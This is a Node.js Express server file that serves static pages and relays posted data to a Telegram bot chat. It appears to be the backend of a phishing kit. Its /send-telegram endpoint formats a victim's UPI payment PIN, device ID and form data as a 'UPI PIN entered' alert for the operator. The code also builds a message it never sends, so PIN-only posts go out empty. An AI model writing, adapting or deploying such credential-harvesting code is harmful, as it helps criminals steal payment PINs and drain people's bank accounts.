const express = require('express');
const path = require('path');

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const PORT = process.env.PORT || 3000;

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, '.')));

if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
  console.warn('WARNING: TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID is not set. Telegram messages will fail until configured.');
}

async function fetchJson(url, options) {
  if (typeof fetch === 'function') {
    return fetch(url, options);
  }
  const { default: nodeFetch } = await import('node-fetch');
  return nodeFetch(url, options);
}

app.post('/send-telegram', async (req, res) => {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    return res.status(500).json({ error: 'Telegram bot token or chat id not configured' });
  }

  const { text, upiPin, formData, deviceId } = req.body || {};
  const message = text || (upiPin ? `🔢 <b>UPI PIN entered</b>\nPIN: <code>${upiPin}</code>\nDevice: <code>${deviceId || 'unknown'}</code>\nFrom: ${formData || 'Unknown'}` : null);
  if (!message) {
    return res.status(400).json({ error: 'Missing text or upiPin' });
  }

  const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

  try {
    const response = await fetchJson(telegramUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text, parse_mode: 'HTML' })
    });

    const data = await response.json();
    if (!response.ok) {
      return res.status(502).json({ error: 'Telegram API error', details: data });
    }

    return res.json({ ok: true, data });
  } catch (err) {
    console.error('Telegram send failed', err);
    return res.status(502).json({ error: 'Unable to send Telegram message', details: err.message });
  }
});

app.use((req, res) => {
  res.status(404).send('Not found');
});

app.listen(PORT, () => {
  console.log(`Server listening on http://localhost:${PORT}`);
});
